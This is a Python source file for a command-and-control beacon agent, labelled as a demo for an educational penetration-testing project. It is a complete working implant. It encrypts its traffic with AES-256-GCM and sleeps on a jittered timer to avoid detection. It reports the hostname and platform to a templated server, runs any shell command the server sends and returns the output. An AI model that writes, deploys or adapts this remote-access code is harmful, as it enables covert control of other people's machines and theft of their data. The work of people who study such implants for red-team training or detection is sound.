"""C2 Agent — HTTP beacon client (FOR DEMO ONLY — Educational VAPT project)

Encryption: AES-256-GCM
  - Every beacon payload is encrypted before transmission.
  - Every server response is decrypted before processing.
  - The symmetric key (AGENT_KEY_B64) is embedded at generation time.
  - Wire format: {"data": "<base64(nonce[12] || ciphertext || tag[16])>"}

Jitter: ±20 % of BEACON_INTERVAL (uniform random multiplier 0.8–1.2).
Agent ID: stable UUID stored in .agent_id beside the script.
"""

import base64
import json
import os
import platform
import random
import socket
import subprocess
import sys
import time
import uuid
from pathlib import Path
from urllib import request as urllib_request
from urllib.error import URLError

# ── Embedded config (replaced at generation time) ──────────────────────────
SERVER_URL        = "{{SERVER_URL}}"
BEACON_INTERVAL   = {{BEACON_INTERVAL}}
AGENT_KEY_B64     = "{{AGENT_KEY_B64}}"      # AES-256 key, base64-encoded
# ───────────────────────────────────────────────────────────────────────────

AGENT_ID_FILE = Path(__file__).resolve().parent / ".agent_id"

# ── AES-256-GCM crypto (embedded — no external project files needed) ────────
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    print("[!] 'cryptography' library is required. Run: pip install cryptography")
    sys.exit(1)


def _get_key() -> bytes:
    return base64.b64decode(AGENT_KEY_B64)


def _encrypt(plaintext: str) -> str:
    """AES-256-GCM encrypt. Returns base64(nonce || ciphertext+tag)."""
    aesgcm = AESGCM(_get_key())
    nonce  = os.urandom(12)                  # 96-bit random nonce
    ct     = aesgcm.encrypt(nonce, plaintext.encode("utf-8"), None)
    return base64.b64encode(nonce + ct).decode("utf-8")


def _decrypt(token: str) -> str:
    """AES-256-GCM decrypt. Raises InvalidTag on tampering/wrong key."""
    raw   = base64.b64decode(token)
    nonce = raw[:12]
    ct    = raw[12:]
    aesgcm = AESGCM(_get_key())
    return aesgcm.decrypt(nonce, ct, None).decode("utf-8")


# ── Agent helpers ───────────────────────────────────────────────────────────

def get_agent_id() -> str:
    """Return stable Agent UUID, persisted to .agent_id file."""
    if AGENT_ID_FILE.exists():
        return AGENT_ID_FILE.read_text(encoding="utf-8").strip()
    agent_id = str(uuid.uuid4())
    AGENT_ID_FILE.write_text(agent_id, encoding="utf-8")
    return agent_id


def jittered_sleep(base_interval: float) -> None:
    """Sleep for base_interval * U(0.8, 1.2)  → ±20 % jitter."""
    multiplier = random.uniform(0.8, 1.2)
    sleep_secs = base_interval * multiplier
    print(f"[*] Next beacon in {sleep_secs:.1f}s  (jitter ×{multiplier:.3f})")
    time.sleep(sleep_secs)


def execute_command(cmd_text: str) -> str:
    """Run a shell command and return combined stdout + stderr."""
    try:
        proc = subprocess.run(
            cmd_text, shell=True, capture_output=True, text=True, timeout=60
        )
        return proc.stdout + proc.stderr
    except subprocess.TimeoutExpired:
        return "Command timed out after 60 seconds"
    except Exception as exc:
        return f"Error: {exc}"


def beacon(checkin_url: str, agent_id: str, pending_result=None) -> dict:
    """
    Build inner JSON → AES-256-GCM encrypt → POST {"data": token}.
    Receive {"data": token} → decrypt → return parsed dict.

    What is encrypted  : agent_id, hostname, platform, command_id, result
    What remains visible: HTTP method, URL, Content-Type header, Host header
    """
    inner = {
        "agent_id": agent_id,
        "hostname": socket.gethostname(),
        "platform": platform.platform(),
    }
    if pending_result is not None:
        inner["command_id"] = pending_result["command_id"]
        inner["result"]     = pending_result["result"]

    encrypted_data = _encrypt(json.dumps(inner))
    outer_payload  = json.dumps({"data": encrypted_data}).encode("utf-8")

    req = urllib_request.Request(
        checkin_url,
        data=outer_payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    with urllib_request.urlopen(req, timeout=10) as resp:
        outer_response = json.loads(resp.read().decode("utf-8"))

    # Decrypt the server response
    if "data" in outer_response:
        decrypted = _decrypt(outer_response["data"])
        return json.loads(decrypted)
    # Fallback: server returned unencrypted error (shouldn't happen normally)
    return outer_response


# ── Main loop ───────────────────────────────────────────────────────────────

def main():
    agent_id    = get_agent_id()
    checkin_url = SERVER_URL.rstrip("/") + "/api/checkin"

    print("=" * 55)
    print("  C2 Agent  (Demo — Educational VAPT Project)")
    print("=" * 55)
    print(f"  Agent ID : {agent_id}")
    print(f"  Server   : {checkin_url}")
    print(f"  Interval : {BEACON_INTERVAL}s  (±20 % jitter)")
    print(f"  Crypto   : AES-256-GCM")
    print("-" * 55)

    pending_result = None

    while True:
        try:
            response       = beacon(checkin_url, agent_id, pending_result)
            pending_result = None
            print(f"[+] Beacon OK  → status: {response.get('status', '?')}")

            cmd = response.get("command")
            if cmd:
                cmd_text = cmd.get("text", "")
                print(f"[+] Command received  (id={cmd['id']}): {cmd_text[:60]}")
                output = execute_command(cmd_text)
                pending_result = {"command_id": cmd["id"], "result": output}
                print(f"    Output ({len(output)} chars captured)")

        except (URLError, OSError) as exc:
            print(f"[!] Connection failed: {exc}")
            time.sleep(BEACON_INTERVAL)
            continue
        except Exception as exc:
            print(f"[!] Unexpected error: {exc}")

        jittered_sleep(BEACON_INTERVAL)


if __name__ == "__main__":
    main()
